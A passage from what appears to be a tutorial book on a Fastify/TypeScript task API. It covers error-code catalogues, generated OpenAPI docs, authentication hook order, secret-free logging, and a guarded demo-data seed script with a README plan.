Errors became stricter. Every error answer now uses a code from one list, and the error
handler checks each error body against that list before sending it:

| Situation                                 | Before                                    | Now                          |
| ----------------------------------------- | ----------------------------------------- | ---------------------------- |
| Malformed JSON                            | `400 FST_ERR_CTP_INVALID_JSON_BODY`       | `400 INVALID_JSON`           |
| An empty body sent as JSON                | `400 FST_ERR_CTP_EMPTY_JSON_BODY`         | `400 INVALID_JSON`           |
| A body over 64 KB                         | `413 FST_ERR_CTP_BODY_TOO_LARGE`          | `413 PAYLOAD_TOO_LARGE`      |
| A form or XML body                        | `415 FST_ERR_CTP_INVALID_MEDIA_TYPE`      | `415 UNSUPPORTED_MEDIA_TYPE` |
| A `text/plain` body                       | `400 VALIDATION_ERROR` (read as a string) | `415 UNSUPPORTED_MEDIA_TYPE` |
| A URL that isn't valid percent-encoding   | `400` in Fastify's format, with the URL   | `400 BAD_REQUEST`, the path  |
| `GET /nope?token=…`                       | `404`, the message repeating `?token`     | `404`, the path only         |
| No token, and a broken request            | `400` (read and validated first)          | `401 UNAUTHORIZED`           |
| A bug: an `AppError` with an unknown code | sent as it is                             | `500 INTERNAL_ERROR`, logged |

And the logs say more, and never too much:

```json
{"level":30,"reqId":"lb-7f3a.42:1","userId":"3f0c…","res":{"statusCode":200},"msg":"request completed"}
{"level":40,"reqId":"9b1e…","userId":"3f0c…","familyId":"77a2…","msg":"refresh token reused: session revoked"}
```

### New files

```
src/plugins/openapi.ts     # builds the OpenAPI document, serves /docs
src/lib/responses.ts       # errorResponses(): the error answers a route documents
src/config/version.ts      # the API version, read from package.json
openapi.json               # the document, committed (`npm run openapi` writes it)
test/openapi.test.ts       # valid OpenAPI, same as openapi.json, every route documented, 401s
test/logging.test.ts       # no secrets in the logs, user ids, request ids, reuse warnings
```

Every routes file now starts with a `schemas` object: what each route accepts and answers,
and its documentation.

### Concept 1: An error code is a promise

Clients write `switch (body.error.code)`. Once a code is out, changing it breaks them, so
codes are part of the API, like URLs. The message is for people and may change.

So the codes are one list, `ERROR_CODES` in `src/lib/errors.ts`, and the `Error` schema
only accepts those: `code: z.enum(ERROR_CODES)`. That one list does three jobs:

- TypeScript refuses `new AppError(404, 'NOT_FUOND', …)`.
- The OpenAPI document lists every code a client can ever see.
- Fastify checks every error answer against the schema before sending it (Concept 3), so
  not even a plugin can slip another code through.

Before this chapter, the errors Fastify raises itself went out with Fastify's internal
names, like `FST_ERR_CTP_INVALID_JSON_BODY`. Those names belong to Fastify: an upgrade
could rename them, and our clients would break without us changing a line. Now the error
handler translates them:

```ts
const CODE_FOR_STATUS = new Map<number, ErrorCode>([
  [401, 'UNAUTHORIZED'],
  [403, 'FORBIDDEN'],
  [404, 'NOT_FOUND'],
  [413, 'PAYLOAD_TOO_LARGE'],
  [415, 'UNSUPPORTED_MEDIA_TYPE'],
  [429, 'RATE_LIMITED'],
]);

function clientErrorCode(err: unknown, status: number): ErrorCode {
  const code = frameworkCodeOf(err);
  if (code !== undefined && INVALID_JSON_CODES.has(code)) return 'INVALID_JSON';
  return CODE_FOR_STATUS.get(status) ?? 'BAD_REQUEST';
}
```

It goes by the HTTP status, because HTTP doesn't change. It reads Fastify's code only to
tell the two JSON errors apart from the other `400`s. Anything it doesn't know becomes
`BAD_REQUEST`: an upgrade can make our answers vaguer, never break them. The same goes for
plugins: when `@fastify/static` refuses a path under `/docs/static` with `403`, the client
gets `FORBIDDEN`.

**Errors before routing.** A few errors happen before Fastify has even found the route: a
URL that isn't valid percent-encoding (`/workspaces/%E0%A4%A`), or an id in the path longer
than 100 characters (`414`; Fastify's `maxParamLength`, which `LIMITS.pathParamChars` now
sets explicitly). They skip the error handler and every hook, so Fastify used to answer them
in its own format, without even an `x-request-id`. Its `frameworkErrors` option hands them
to us instead (`answerFrameworkError()` in the error handler), and we write their messages
ourselves: Fastify's repeated the whole URL, query string included.

**The API reads JSON only.** Fastify reads two body types out of the box: JSON and
`text/plain`. A `text/plain` body (what `fetch()` sends for a string body if you forget the
`Content-Type`) reached the routes as a string, and failed validation with a puzzling
"expected object, received string". `app.removeContentTypeParser('text/plain')` turns it
into a `415`, which says what's wrong.

**The standard alternative: Problem Details.** RFC 9457 defines a standard format for
errors, `application/problem+json`:
`{ "type": "https://example.com/errors/email-taken", "title": "…", "status": 409, "detail": "…" }`.
Its `type` URL plays the role of our `code`. We kept the shape clients have used since
chapter 2, which carries the same information; Exercise 1 switches to the standard.

### Concept 2: Documentation generated from the code

**OpenAPI** is the standard way to describe an HTTP API: one JSON (or YAML) document that
lists every path, what each accepts and answers, and how to authenticate. Tools read it:
Swagger UI turns it into the `/docs` page, Postman imports it, and generators write typed
clients from it in most languages.

Written by hand, such a document drifts: someone adds a field and forgets the docs. Ours is
generated by `@fastify/swagger` from the same Zod schemas that check every request and
answer. A field the API accepts is in the docs because it's the same object.

Each route declares its contract in the `schemas` object at the top of its file:

```ts
const schemas = {
  delete: {
    tags: ['workspaces'], // its group on /docs
    operationId: 'deleteWorkspace', // the function name in a generated client
    summary: 'Delete a workspace',
    description: 'For its owners. Its projects, tasks and invitations are deleted with it.',
    params: WorkspaceParams,
    response: { 204: z.null().describe('Deleted'), ...errorResponses(400, 401, 403, 404) },
  },
} satisfies Record<string, FastifySchema>;

app.delete('/:workspaceId', { schema: schemas.delete }, async (request, reply) => { … });
```

`satisfies` checks the shape (a typo like `sumary` is an error) without widening the types,
so the handler still knows exactly what `request.params` holds.

**Named schemas.** `.meta({ id: 'Task' })` makes a schema a named _component_: the document
defines `Task` once, under `components.schemas`, and every answer that contains a task
points to it with `"$ref": "#/components/schemas/Task"`. Client generators turn components
into named types.

**Who needs a token.** The document says once, at the top, that every route needs a bearer
token (`security: [{ bearerAuth: [] }]`). Public routes say otherwise with `security: []`.
Swagger UI shows a padlock on the others and an **Authorize** button: paste an access token
there, and "Try it out" sends it.

**A page that can't be turned against its readers.** `/docs` is served with a
`Content-Security-Policy` header (`staticCSP: true`). It tells the browser to run only
scripts that come from the API itself, never inline ones, so even text slipped into a
description could not run as code. The policy is strict enough that the browser also
refuses an inline `<style>` that Swagger UI adds to color its own logo: the console says
so, and it's harmless.

**OpenAPI 3.1** describes data with plain JSON Schema (draft 2020-12). Version 3.0 used a
dialect of its own, with differences like `nullable: true` instead of
`"type": ["string", "null"]`. We generate 3.1.

### Concept 3: Error answers are documented, and checked

A route lists the errors its own logic can produce:

```ts
response: { 200: Project.describe('The project'), ...errorResponses(400, 401, 404) },
```

`errorResponses()` adds `default`: the errors any route can give (`413`, `415`, `500`…).
Each status comes with a description and a typical example, so the docs show `NOT_FOUND`
under `404` and `FORBIDDEN` under `403`. The examples are typed: one with a code that isn't
in the list doesn't compile.

These aren't only docs: every answer is checked before it's sent. Fastify serializes a
handler's answer with the schema for its status, and one that doesn't fit becomes a `500`,
logged as "response does not match its schema". Error answers are checked by the error
handler itself, before Fastify sees them:

```ts
function sendError(reply: FastifyReply, status: number, body: ErrorBody, cause?: unknown) {
  const checked = ErrorResponse.safeParse(body);
  if (checked.success) return reply.code(status).send(checked.data);
  const issues = checked.error.issues;
  reply.log.error({ err: cause, status, issues }, 'response does not match its schema');
  return reply.code(500).send(INTERNAL_ERROR);
}
```

Why not leave error answers to Fastify's check too? Because Fastify runs our error handler
only once per request. If the answer our handler produces fails Fastify's check, that second
error goes to Fastify's own error handler, which answers in Fastify's shape:
`500 FST_ERR_FAILED_ERROR_SERIALIZATION`, exactly what the catalog exists to prevent. So an
`AppError` with a code that isn't in the list, the not-found answer and the errors from
before routing all go through `sendError()`, and one that doesn't fit becomes our generic
`500`. The review found this one (see "What the review found").

### Concept 4: A committed copy of the document

`openapi.json`, at the root of the repository, is the document exactly as `/docs/json`
serves it. A test compares the two:

```ts
await expect(`${JSON.stringify(app.swagger(), null, 2)}\n`).toMatchFileSnapshot('../openapi.json');
```

Change a route, and this test fails until you run `npm run openapi` (which rewrites the
file) and commit the result. Why keep a generated file? For the same reason as
`package-lock.json`: it makes a change visible in review. A pull request that renames a
field shows the rename in `openapi.json`, where a reviewer sees "this breaks clients" even
when the code change looked innocent. Tools like `oasdiff` compare two versions and flag
the breaking changes (Exercise 3).

The same test file also checks that:

- the document is valid OpenAPI 3.1, against the official schema
  (`@seriousme/openapi-schema-validator`);
- every route has an `operationId`, a summary, one group, a `default` answer, and a real
  description for every answer;
- every error example is a valid `Error`.

### Concept 5: Check the token before reading the body

Fastify handles a request in steps, and a hook can run at each one:

```
onRequest → preParsing → (body read) → preValidation → (validation) → preHandler → handler
```

`authenticate` used to be a `preHandler`, which runs after validation. So a stranger with
no token who sent a broken body got `400 VALIDATION_ERROR`, with `details` explaining what
the body should contain. The API answered questions from people it didn't know, and read
up to 64 KB of their JSON for free.

Now it's an `onRequest` hook, the very first step:

```ts
app.addHook('onRequest', app.authenticate);
```

Without a valid token, the answer is `401` before the body is even read. A test checks it
for every protected route in the document. Without a token, it sends ids that aren't ids,
`?limit=0` and broken JSON, and expects `401`: a route that read or validated any of that
before checking the token would answer `400`. Two routes have nothing to read or validate,
`GET /users/me` and `GET /workspaces`, so for them the order makes no difference, and the
test can't tell. The routes come from the document itself, so a new route is covered
without anyone remembering to add it.

### Concept 6: Logs that say who, and which request, but never a secret

**Who.** Once the token checks out, `authenticate` adds the user's id to the request's
logger:

```ts
if (canSetBindings(request.log)) request.log.setBindings({ userId: request.user.sub });
```

Every later line of that request carries it, the "request completed" line included,
because a request and its reply share one logger. "Which user got these 500s?" becomes a
search. Each request has its own logger, so the id never sticks to the next request's
lines (a test checks that too). `setBindings` comes from pino, the logger Fastify uses, but
Fastify's types don't list it: the small type guard `canSetBindings()` checks that it's
there instead of assuming it.

**Which request.** Every request gets an id, sent back in the `x-request-id` header. When a
proxy or another service in front of the API already gave the request an id, we keep it:
then one id follows the request through every service, and their logs line up. But a header
is input like any other, so we only take it if it looks like an id:

```ts
const UPSTREAM_REQUEST_ID = /^[\w.:-]{1,128}$/;
```

Letters, digits and `- _ . :`, at most 128 characters (rule 3): enough for a UUID and most
tracing ids, and nothing that could break a log line or a header. Anything else gets a fresh
UUID. And since any client can send this header, the id is for finding log lines, never
for trusting anything.

**Suspicious events.** Reusing a refresh token means a copy may be in the wrong hands
(chapter 2, Concept 5). That's now a warning, logged with the request's own logger (so it
has the request id), naming the user and the session, never the token. It happens on both
paths: a token sent again after it was used, and two requests using it at the same moment.
One function, `endStolenSession()`, handles both, so they can't drift apart. The test for
the second path takes the user's lock first, and only then starts two refreshes: both find
the token unused, then queue for the lock. The race happens every time, not by luck (the
review found an earlier version that only won it most of the time).

The log levels, as this project uses them:

| Level            | When                                       | Example                                 |
| ---------------- | ------------------------------------------ | --------------------------------------- |
| `error`          | Something is broken: someone must look     | an unhandled error, the database down   |
| `warn`           | Nothing is broken, but someone should look | a refresh token used twice              |
| `info`           | The normal story of each request           | "incoming request", "request completed" |
| `debug`, `trace` | Details for a developer, off in production |                                         |

**Never a secret.** The `Authorization` and `Cookie` headers were already redacted. Now a
test proves the logs hold no secrets: it records every line at the most verbose level
(`trace`) while signing up, logging in, refreshing, inviting, failing a login and sending a
bad token, then searches all of it for the password and every token. `buildApp()` takes a
`logStream` so the test can read the lines:

```ts
const lines: string[] = [];
app = await buildTestApp(
  { LOG_LEVEL: 'trace' },
  { logStream: { write: (line) => lines.push(line) } },
);
```

If someone later logs request bodies "just to debug something", this test fails.

The URL is the one part of a request that is always logged (on the "incoming request" line,
query string included), as in any web server's access log. So the API never takes a secret
in a URL: passwords and tokens only travel in headers and bodies.

### Concept 7: When a library gets it almost right

Three things didn't come out right on their own. Each fix is a few lines, with a comment
saying why, and the committed `openapi.json` shows the result:

1. **Two copies of every named schema.** fastify-type-provider-zod writes each named schema
   twice: `Task` as the API sends it and `TaskInput` as the API reads it, because a schema
   that transforms its input reads one shape and produces another. Ours are only ever sent,
   so 15 `…Input` schemas were clutter on `/docs`. `usedSchemasOnly()` keeps the schemas
   that some route uses, directly or through another schema.
2. **Examples dropped next to a `$ref`.** OpenAPI 3.0 ignored anything written next to a
   `$ref`, and @fastify/swagger deletes it, even in 3.1. So the example of each error
   answer, which Zod writes next to `"$ref": "#/components/schemas/Error"`, vanished, and
   the docs showed `VALIDATION_ERROR` under every status. `exampleBesideSchema()` moves the
   example into the answer's `content`, where OpenAPI keeps examples anyway.
3. **`/workspaces/` instead of `/workspaces`.** A route `/` in a plugin with the prefix
   `/workspaces` answers both with and without the slash, and the docs listed the one with
   it. `routerOptions: { ignoreTrailingSlash: true }` makes Fastify register a single
   route, which answers both.

They were found by reading the generated document and looking at the page, not only by
checking that they exist. The fixes came from reading the libraries' code in
`node_modules`: the answer to "why does it do that?" is usually twenty lines away.

### Concept 8: The Power of Ten rules in this chapter

- **Rule 2 (every loop has a bound):** `usedSchemasOnly()` follows references in rounds:
  at most one round per schema, and it stops as soon as a round finds nothing new. The test
  helper that waits for a lock gives up after 60 tries (about 3 seconds).
- **Rule 3 (everything has a bound):** a request id from upstream is at most 128
  characters, an id in the path at most 100 (`LIMITS.pathParamChars`, `414` above), and a
  body at most 64 KB (`413`).
- **Rule 5 (assertions):** every answer is checked against its schema before it's sent. An
  answer that doesn't fit becomes a `500` and a log line, never a malformed body.
- **Rule 8 (no escape hatches):** this chapter needed two type assertions, both because
  `Object.fromEntries()` forgets which keys and values it got: `as S` in `usedSchemasOnly()`
  and `as Pick<…>` in `errorResponses()`. Each has a comment saying why it's safe.

### How we know the tests work

As in chapter 5, each new test was run against the bug it's meant to catch:

| Bug put in on purpose                                            | Caught by                                      |
| ---------------------------------------------------------------- | ---------------------------------------------- |
| `authenticate` back in `preHandler`, in any routes file but one¹ | the "401 before reading or validating" test    |
| The same, for the `GET` routes of `tasks.routes.ts` only         | the same test (the invalid ids and `?limit=0`) |
| `security: []` missing on the login route                        | the same test, and the `openapi.json` test     |
| Fastify's JSON errors not translated                             | the `INVALID_JSON` test                        |
| Codes for plugin errors not by status (`403` → `BAD_REQUEST`)    | the plugin error test                          |
| The `text/plain` parser kept                                     | the "JSON only" test                           |
| No `frameworkErrors`                                             | the "errors from before routing" test          |
| Fastify's message kept for a bad URL (query string included)     | the same test                                  |
| The not-found message repeating the query string                 | the unknown route test                         |
| Error answers not checked by `sendError()`                       | the unknown code test (Fastify's shape)        |
| An `AppError` with a code that isn't in the list                 | the unknown code test, and 13 workspace tests  |
| An example with a code that isn't in the list                    | the examples test                              |
| Examples left next to the `$ref`                                 | the examples test, and the `openapi.json` test |
| The `…Input` copies kept                                         | the `openapi.json` test                        |
| No `ignoreTrailingSlash`                                         | the `openapi.json` test                        |
| No `setBindings`                                                 | the "which user" test                          |
| Any `x-request-id` accepted                                      | the `requestIdFor()` tests                     |
| Request bodies logged                                            | the "no password or token" test                |
| The refresh token added to the reuse warning                     | the reuse warning test                         |
| The user id bound before the token is verified                   | the "which user" test (a forged token)         |
| `_` refused in a request id                                      | the `requestIdFor()` tests                     |
| No warning when two requests use one refresh token               | the "same moment" test                         |

¹ `users.routes.ts`: its one route, `GET /users/me`, has nothing to read or validate, so the
order of the checks makes no difference there.

### What the review found

Before the pull request, three reviewers went through the step independently, each with one
question: is the code right, is every sentence of the docs true, and do the tests test what
they say? Each one ran things rather than only reading, and every finding was reproduced
before it was fixed:

| Found                                        | What could happen                                                                                                        | Fix                                                              |
| -------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------ | ---------------------------------------------------------------- |
| Error answers checked only by Fastify        | An `AppError` with a code that isn't in the list reached the client as `500 FST_ERR_FAILED_ERROR_SERIALIZATION`          | `sendError()` checks every error answer (Concept 3)              |
| The `401` test used valid ids and no query   | A `GET` route that validated its input before the token passed it, and told strangers what a request should contain      | The test sends invalid ids and `?limit=0` too (Concept 5)        |
| Fastify's message for a malformed URL        | The `400` repeated the whole URL, query string included                                                                  | Our own message, with the path only (Concept 1)                  |
| Fastify also reads `text/plain`              | A text body got `400 VALIDATION_ERROR`, not the `415` the docs promised                                                  | The API reads JSON only (Concept 1)                              |
| Plugin errors coded by Fastify's code        | A `403` from `@fastify/static` came as `BAD_REQUEST`, which the README listed only under `400` and `414`                 | Codes go by status (Concept 1)                                   |
| The HTTP server answers some requests itself | Unreadable requests, headers over 16 KB, slow requests and requests during a shutdown get Fastify's shape, no request id | The README and `/docs` name these exceptions (Exercise 7)        |
| The race test sent its requests too soon     | Now and then a refresh took the lock before the test did: a timeout in 2 runs out of 48, and the lock left held          | Refreshes start once the lock is held, and it is always released |
| The reuse warning test checked fields only   | A warning that also held the refresh token passed                                                                        | It checks that the token is nowhere in the logs                  |

The tests review also found smaller gaps, each shown with a bug the tests let through: no
test sent a forged token to check that it names no one in the logs, no test used `_` in a
request id, and the Content-Security-Policy was checked on a script instead of the page.
And the docs review found sentences that said a little more than the truth: "each line of
a request names the user" (not the first one, "incoming request", logged before the token
is checked); "nobody can find out which emails have an account" in the login route's
description (signing up tells, with `EMAIL_TAKEN`); two "Build it yourself" steps that
didn't work as written; and Rule 8 counting one type assertion where there were two.

The first row is the lesson. That very bug had been put in on purpose (the table above,
"An `AppError` with a code that isn't in the list"), and 13 tests caught it: they expected
`404` and got `500`. Nobody looked at the body of that `500`. A test that checks the whole
answer, not only its status, would have shown Fastify's shape at once. When a test is about
what a client receives, check all of what it receives.

The race test is chapter 5's lesson again: a test that fails now and then is a bug report
about the test. It started the lock-holding transaction and the two refreshes at the same
moment, and the lock usually went to the transaction, because it asked first. Run 48
times, it failed twice. "Usually first" is a race of its own; waiting for the lock
(`await lockTaken`) is not. Run 50 times since, it never failed.

### Build it yourself

1. Register `@fastify/swagger` with `jsonSchemaTransform`, and `@fastify/swagger-ui` with
   `routePrefix: '/docs'` (the first builds the document, the second serves it). Open
   `/docs/json` and read what it generates for one route before adding anything.
2. Add the `bearerAuth` security scheme and the global `security: [{ bearerAuth: [] }]`:
   every route gets a padlock on `/docs`. Then add `tags`, `summary` and `operationId` to
   one route, and `security: []` to a public one, and watch its padlock disappear.
3. Name `Task` with `.meta({ id: 'Task' })` and find its `TaskInput` copy in the document.
   Then write `usedSchemasOnly()`.
4. Write `errorResponses()` and give one route its error answers. Make an `AppError` use a
   code that isn't in the list (with `as` to get it past TypeScript), and look at the whole
   answer, not only its status: Fastify's shape. Then write `sendError()`.
5. Commit the document with `toMatchFileSnapshot()`, change a route's summary, and watch
   the test fail until you run `npm run openapi`.
6. Move `authenticate` from `preHandler` to `onRequest` in one file, after writing the test
   that sends invalid ids, an invalid query and broken JSON without a token. Watch it fail
   first.
7. Record the logs in a test, add a `preHandler` that logs `request.body`, and watch the
   secrets test fail.

### Exercises

1. **Problem Details.** Switch the error format to RFC 9457 (`application/problem+json`,
   with `type`, `title`, `status` and `detail`). What happens to clients that switch on
   `error.code`? How would you roll it out without breaking them? (Hint: the `Accept`
   header, or a new version of the API.)
2. **A typed client.** Generate TypeScript types from `openapi.json` with
   `openapi-typescript`, and write a small script with `openapi-fetch` that logs in and
   lists your workspaces. Rename a field in a response schema, regenerate: what does the
   compiler say about your script?
3. **Breaking changes in CI.** Add a job that compares the pull request's `openapi.json`
   with `main`'s using `oasdiff breaking`, and fails on a breaking change unless the pull
   request has a `breaking-change` label.
4. **Which codes, exactly?** The docs list the statuses of each route, but not which codes
   each can produce (a `404` can be `NOT_FOUND` or `INVITATION_NOT_FOUND`). Document them
   per route. Could a test check that a route never answers a code it doesn't list?
5. **Follow a request into the database.** Postgres can show which request a slow query
   belongs to if the query carries the request id, in `application_name` or in a SQL
   comment. How would you pass `request.id` down to Prisma, and what would it cost?
6. **Docs behind a switch.** Some teams hide `/docs` in production. Add a `DOCS_ENABLED`
   setting. Is hiding the docs a real defense? What does the API reveal anyway?
7. **Below the API.** The HTTP server answers a few requests itself, in Fastify's shape: one
   it can't read, headers over 16 KB, a request slower than 30 seconds (README, "Errors").
   Answer them in ours with Fastify's `clientErrorHandler` option, which gets the raw
   socket. Test it with `node:net`, since `app.inject()` never goes through a socket. What
   would an `x-request-id` mean for a request that could not even be read?

### Words to know

error code catalog · RFC 9457 Problem Details · framework errors · OpenAPI · Swagger UI ·
component and `$ref` · `operationId` · security scheme (bearer) · snapshot test ·
breaking change · request lifecycle and hooks (`onRequest`, `preHandler`) · log bindings ·
request id (correlation id) · log levels · log redaction · Content-Security-Policy

---

## Chapter 7: Demo data, and a README for a reader in a hurry

### What we built

Two things that make the project easy to try and easy to judge.

**Demo data with one command.** `npm run db:seed` fills an empty database with a small
company's team and their work (with Docker: `docker compose run --rm seed`):

```
Demo data loaded: 4 users, 2 workspaces, 4 projects, 42 tasks and 1 pending invitation.
Log in with the password "demo-password" as:
  alice@example.com   owner of Acme Inc., member of Wilson Design
  bob@example.com     admin of Acme Inc.
  carol@example.com   member of Acme Inc.
  dave@example.com    owner of Wilson Design
Then open /docs on the running API: log in with POST /auth/login, and press Authorize.
```

**A new README**, written for two readers: someone who gives the project 30 seconds (a
recruiter, say), and the engineer they forward it to, who gives it five minutes and checks
what it claims. Concept 8 explains how it's built.

### New files

```
prisma/demo-data.ts              # what the demo holds: the users, workspaces, projects and tasks
prisma/seed.ts                   # how it's loaded: through the API, behind two guards
test/seed.test.ts                # the data, the guards, and the README's demo instructions
docs/images/api-docs.png         # screenshots for the README, taken with the demo data
docs/images/api-docs-try-it.png
```

Also changed: `prisma.config.ts` (the seed command), `package.json` (`npm run db:seed`),
the `Dockerfile` (the migration image says `NODE_ENV=production`), `docker-compose.yml` (a
`seed` job), CI (the smoke test loads the demo data and logs in as Alice, and a new job runs
the README's quick start), `invitations.service.ts` (it exports `pending()`), and the
README, rewritten.

### Concept 1: Three kinds of "seed data"

The rows a fresh database starts with come in three kinds, and they don't belong together:

| Kind           | Example                                 | Where it lives                | In production? |
| -------------- | --------------------------------------- | ----------------------------- | -------------- |
| Reference data | countries, plans, the roles of a system | a migration                   | yes            |
| Demo data      | Acme Inc. and its tasks                 | a seed script                 | never          |
| Test data      | the team `createTeam()` makes           | each test, made for that test | never          |

This API has no reference data: its fixed lists (roles, statuses, priorities) are enums in
the schema, created by the migrations. The seed is demo data only, and the tests don't use
it: each test still makes the data it needs, like the team `createTeam()` builds (chapter 4,
Concept 11). A test that relied on the demo data would break the day someone renames a demo
task.

### Concept 2: Through the front door

There are three ways to put rows in a database, from the fastest to the safest:

| Way                                          | Speed         | Which rules apply                             |
| -------------------------------------------- | ------------- | --------------------------------------------- |
| SQL `INSERT`, or Prisma's `createMany()`     | fastest       | only the database's: types, keys, constraints |
| Calling the services (`AuthService`, …)      | fast          | the services' rules, not the routes'          |
| Sending requests to the API (`app.inject()`) | a few seconds | every rule: the same path as any client       |

The seed takes the third way. It builds the app with `buildApp()` and sends the requests a
client would: it signs up four users (each password hashed with argon2), creates the
workspaces, invites the members and accepts each invitation as the invitee, then creates
the projects and the tasks. `app.inject()` (chapter 1, Concept 7) needs no server and no
port, so the seed is one command, with or without the API running.

What that buys:

- **The demo data can't be something the API would refuse.** A task assigned to someone
  outside the workspace, a member who skipped the invitation, a plain-text password: the
  API answers `400`, `403` or `404`, and the seed stops.
- **It can't fall behind the rules.** When a rule changes, the seed either still works or
  fails, and `test/seed.test.ts` runs it on every pull request.
- **It's the API's first real client.** It writes only through the documented routes. (It
  reads the database directly twice: to check that it's empty, and to count what it made.)

And what it costs: it can only do what the API can. Every row gets `createdAt` = now (the
API has no way to backdate), and it isn't one transaction: each request commits its own.
If one is refused halfway, everything before it stays in the database, and the seed says so
(`SeedStopped`): "The database now has part of the demo data", then how to start over,
locally and with Docker (Concept 3).

The data itself lives apart from the code that loads it: `demo-data.ts` says _what_,
`seed.ts` says _how_. The tasks are a table, one row each, which reads better than 42
objects:

```ts
['Write the home page copy', 'IN_PROGRESS', 'HIGH', -2, 'alice'],
['Review the legal pages with a lawyer', 'TODO', 'MEDIUM', -1, 'alice'],
```

Its types come from the API's own schemas (`CreateTaskBody['status']`, the roles an
invitation accepts), so a status the API doesn't know doesn't compile.

### Concept 3: Two guards, because the password is public

Every demo account has the same password, `demo-password`, and the README publishes it.
Anyone can log in as Alice wherever the demo data exists. So the seed must never run where
that matters:

1. **Not in production.** `refusalFor()` refuses when `NODE_ENV` is `production`.
2. **Only into a database with no users.** `refuseUnlessEmpty()` refuses if there is even
   one user, so demo accounts are never mixed with real ones.

The second guard doesn't make the first one redundant. A production database has no users
on its first day either, right after its first migration: then only `NODE_ENV` stands
between it and four accounts with a published password.

A third line of defense is where the seed lives: in `prisma/`, outside `src/`. The API
image contains only what `tsconfig.build.json` compiles from `src/`, so it carries neither
the seed nor the password. The seed runs from the migration image, which keeps the
development tools (`tsx`). Real deploys run that image too (to migrate), so it's the image
that must say it's production, and it does: `ENV NODE_ENV=production`. There, the seed
refuses unless it's told otherwise on purpose, as the Compose `seed` job and CI do, with
`NODE_ENV=development`.

The seed never deletes anything. A seed that starts by emptying the tables is one wrong
`DATABASE_URL` away from wiping a real database. To start over, you run a command that says
what it does: `npx prisma migrate reset` locally (it asks first, then deletes everything),
or `docker compose down -v` with Docker (it deletes the database's volume). The seed's
messages give both.

Many seeds are _idempotent_ instead: they "upsert" each row by a unique key, so running them
twice is the same as once. That's a fine choice too, but an upsert quietly merges the demo
into whatever is already there, and a user who changed a demo password would get it reset.
Refusing makes the state of the database obvious.

### Concept 4: Data that tells a story

`Task 1`, `Task 2`, `Task 3` shows nothing. Each part of the demo is there to show a feature,
and `demo-data.ts` says which:

- **Roles:** in Acme Inc., Alice is the owner, Bob an admin and Carol a member.
- **Tenants:** Alice is also a member of Wilson Design, Dave's workspace. Dave isn't in Acme,
  so for him its URLs answer `404` (chapter 4, Concept 4).
- **Invitations:** Erin is invited to Acme but has no account yet: a pending invitation.
  Like any invitation, it expires after 7 days (`INVITATION_TTL_DAYS`), and the README says
  so.
- **Pagination:** "Website relaunch" has 25 tasks, so its list has a second page.
- **Filters:** every status and priority, due dates past, near and far, one task with no due
  date, and tasks nobody is assigned to.
- **Permissions:** each task is created by the person it's assigned to, or by the project's
  creator when nobody is. So Carol may delete the tasks she created, and gets `403` for the
  others (chapter 5, Concept 10).

The cast is the tests' cast (chapter 4, Concept 11), grown up: the same four people in the
same roles, now with surnames and work to do. The names are invented, the emails use
`example.com` (a domain reserved for examples: mail sent there reaches no one), and the
titles are the kind a real team writes. A reader follows "Write the home page copy" without
effort.

### Concept 5: Dates relative to today, everything else fixed

With fixed due dates (`2026-12-10`), the demo would rot: a year later every task would be
overdue. So a task's due date is a number of days from the day the seed runs:
`dueInDays: -2` is two days ago. `dayAfter()` counts in whole UTC days, like every date of
the API (chapter 5, Concept 8).

Everything else is the same on every run: the same users, workspaces and tasks, created one
request at a time, in the order of the file. (`Promise.all()` would be faster, and would
create the tasks in a different order each time.)

"Today" is a parameter, not a call to `new Date()` buried inside: `seedDemoData(app, today)`.
The command passes the real date; the tests pass `2026-12-01`, so they can say exactly
which tasks are overdue (`2026-11-29` and `2026-11-30`). Passing the clock in, instead of
reading it inside, is what makes code that depends on time testable.

### Concept 6: A one-off job in Docker Compose

```yaml
seed:
  build: { context: ., target: migrate }
  command: ['/app/node_modules/.bin/tsx', 'prisma/seed.ts']
  profiles: [demo]
  depends_on:
    migrate:
      condition: service_completed_successfully
  environment:
    NODE_ENV: development # the migrate image says production, where the seed refuses
```

Like `migrate`, `seed` is a job: it runs, then exits. A **profile** keeps it out of
`docker compose up` (which starts only the services without one), and naming it starts it:
`docker compose run --rm seed`. `depends_on` makes Compose run the migrations first, and
`--rm` deletes the job's container when it's done.

The README's Docker instructions are tested too. CI's `compose` job runs them as written:
`docker compose up --build -d`, then `docker compose run --rm seed`; then it logs in as
Alice with `curl` and checks that she owns Acme Inc. The smoke test of the images (chapter 3) does the same with `docker run`, after checking that the migration image refuses to seed
when nobody says otherwise (Concept 3).

### Concept 7: Testing a seed

`test/seed.test.ts` checks three things:

1. **The data is what `demo-data.ts` says.** The counts match (and they're the numbers the
   README quotes), each demo user logs in with the published password and has the roles the
   summary lists, and every task of every project has the title, status, priority, due
   date, assignee and creator the file gives it, in the file's order.
2. **The stories work.** Dave gets `404` for Acme; "Website relaunch" has 20 tasks on its
   first page and 5 on the second; the due date filters find the two overdue tasks and the
   two due this week; Carol deletes her own task and gets `403` for one Alice created; and
   Erin's invitation, sent by Bob, is pending.
3. **The guards hold.** In production it refuses; with one user in the database it refuses
   and changes nothing; with no tables it says to run the migrations; when the API refuses a
   request (a quota smaller than the demo: `MAX_TASKS_PER_PROJECT=10`), it stops and says
   what is left; and any other error (a database that doesn't exist) comes out as it is.
   Both messages say how to start over, locally and with Docker.

The command itself is tested through `runSeed()`, which returns the exit code and the
message instead of printing them. Only the last block of `seed.ts` runs outside the tests:
it calls `runSeed()` with the real date, prints the message and sets the exit code. CI runs
it twice, in the smoke test and in the `compose` job.

A last test keeps the README honest. It reads `README.md` and checks its demo section
against `demo-data.ts`: the numbers, the password, one row per account with the roles
`rolesOf()` gives, and how long Erin's invitation lasts. Make Carol an admin in `demo-data.ts`, and the test fails until the
README says so too (Concept 8).

### Concept 8: A README for a reader in a hurry

A README has two readers, and they don't read it the same way:

- **The 30-second reader**, a recruiter or a hiring manager, reads the first screen and
  decides whether to go on. They want to know what it is, what it's built with, and whether
  it works.
- **The five-minute reader**, the engineer they forward it to, checks what the first screen
  claims: they run it, read the diagrams, and look for the reasons behind the decisions.

So the README follows that order:

| Part                                                | Answers                                          |
| --------------------------------------------------- | ------------------------------------------------ |
| The first lines and the badges                      | What is it, built with what? Do its checks pass? |
| "What it shows", a screenshot, the tech stack       | What is there to see in it?                      |
| "Try it in a few minutes" and the demo accounts     | Does it really work? (See for yourself.)         |
| The two diagrams, "Design decisions and trade-offs" | How is it built, and why that way?               |
| "Quality and security"                              | What keeps it working?                           |
| Endpoints, errors, scripts                          | How do I use it?                                 |

